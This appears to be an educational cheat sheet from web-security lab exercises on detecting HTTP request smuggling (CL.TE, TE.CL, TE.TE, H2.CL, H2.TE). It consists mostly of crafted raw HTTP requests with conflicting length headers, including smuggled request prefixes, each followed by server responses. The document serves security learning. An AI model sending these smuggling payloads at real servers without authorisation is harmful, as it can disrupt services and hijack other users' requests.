<h1>How to Identify HTTP Desync Vulnerabilities - FOR EDUCATIONAL PURPOSES ONLY</h1>

Here we will learn how to Identify HTTP Desync using various tehchniques. If the front-end and back-end are vulnerable to HTTP Desync, we can potentially achieve HTTP Request Smuggling.

<h2>CL.TE Identification</h2>

The front end uses content length to frame the boundary of a request, while the backend uses chunked data.

**CL.TE - Cause A Time Delay/Server Timeout**

[REQUEST]

```
POST / HTTP/1.1
Host: 0ab100b904c5e6c582587975007900ff.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 6

3
abc
X
```

[SERVER RESPONSE - TIMEOUT]

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```


**CL.TE - Cause A Differential Response**

[REQUEST - SEND TWICE]

```
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 55

0

GET /fakepath6942031337.txt HTTP/1.1
X-Ignored: X
```

[RESPONSE 1 - TRUNCATED]

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=B7zhxbKMKvFOgLv9rrmQlSJqsTgyx9M3; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 8147
```

[RESPONSE 2]

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=eqwApntsg3Sf876u59aaqVyjiCQJG0eu; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```

<h2>TE.CL Identification</h2>

The front-end uses chunked data to frame the boundaries of the request, while the back-end uses content-length.

**TE.CL - Cause A Time Delay/Server Timeout**

[REQUEST]

```
POST / HTTP/1.1
Host: 0a47004703dce3878170ee02001900fb.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

[SERVER RESPONSE - TIMEOUT]

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```

**TE.CL - Cause A Differential Response**

[REQUEST - SEND TWICE]

```
POST / HTTP/1.1
Host: 0a2a00eb03bb5c49816e612d0018006c.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

9e
GET /404 HTTP/1.1
Host: 0a2a00eb03bb5c49816e612d0018006c.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 144

x=
0


```

[RESPONSE 1 - TRUNCATED]

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=QoAtWz1wWRanKVZAIeauOHgdnz8vbpTu; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 7994
```

[RESPONSE 2]

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=pzGOxiBX4uracP5varEGhHo23jgKTTG6; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```

<h2>TE.TE Identification</h2>

**TE.TE - Cause A Time Delay/Server Timeout**

```
POST / HTTP/1.1
Host: 0aef00110308c685817235e300bf0023.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked
Transfer-Encoding: fakechunked

0

X
```

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```

**TE.TE - Cause A Differential Response**

[REQUEST]

```
POST / HTTP/1.1
Host: 0aef00110308c685817235e300bf0023.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: fakechunked

a8
GET /fakepath69420 HTTP/1.1
Host: 0aef00110308c685817235e300bf0023.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

[RESPONSE 1]

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=8x3prwFvSYHmxfPqCnmfdQG2nOtOweOb; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11421
```

[RESPONSE 2]

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=YPwYZs36JnuTx53yWttEh30NXVAvBncb; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```

<h1>How To Identify HTTP/2 Desync Vulnerabilities - FOR EDUCATIONAL PURPOSES ONLY</h1>

<h2>H2.CL Identification</h2>

**H2.CL - Cause A Differential Response**

[REQUEST - SEND TWICE]

```
POST / HTTP/2
Host: 0a2f00cd04583971850a5df900b100ff.web-security-academy.net
Content-Length: 0

GET /fakepath6942031337 HTTP/1.1
Host: exploit-0a0200f40406393185c65c6d015d0092.exploit-server.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
```

[RESPONSE 1]

```
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=7yhjAVcOEXuXrKkH7HB2JEX5ccezd2BX; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 11910
```

[RESPONSE 2]

```
HTTP/2 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=0hhuGBpTLt3BVFpOmZkWyz24RRi4PqC2; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 11

"Not Found"
```

<h2>H2.TE Identification</h2>

**H2.TE - Cause A Time Delay/Server Timeout**

[REQUEST]

```
POST / HTTP/2
Host: 0a6d00d703b44a528082c66d00840056.web-security-academy.net
Transfer-Encoding: chunked

1
a
```

[RESPONSE]

```
HTTP/2 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```

**H2.TE - Cause A Differential Response**

[REQUEST - SEND TWICE]

```
POST / HTTP/2
Host: 0a6d00d703b44a528082c66d00840056.web-security-academy.net
Transfer-Encoding: chunked

0

GET /fakepath6942031337.txt HTTP/1.1
Host: 0a6d00d703b44a528082c66d00840056.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

[RESPONSE 1]

```
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=1SrmtLsvIwh4eG6sERrZ5IsovDCOkQ74; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 8766
```

[RESPONSE 2]

```
HTTP/2 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=2eUsqUrIttnlK6rPhqmKCYHCGgmbcJS8; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 11

"Not Found"
```
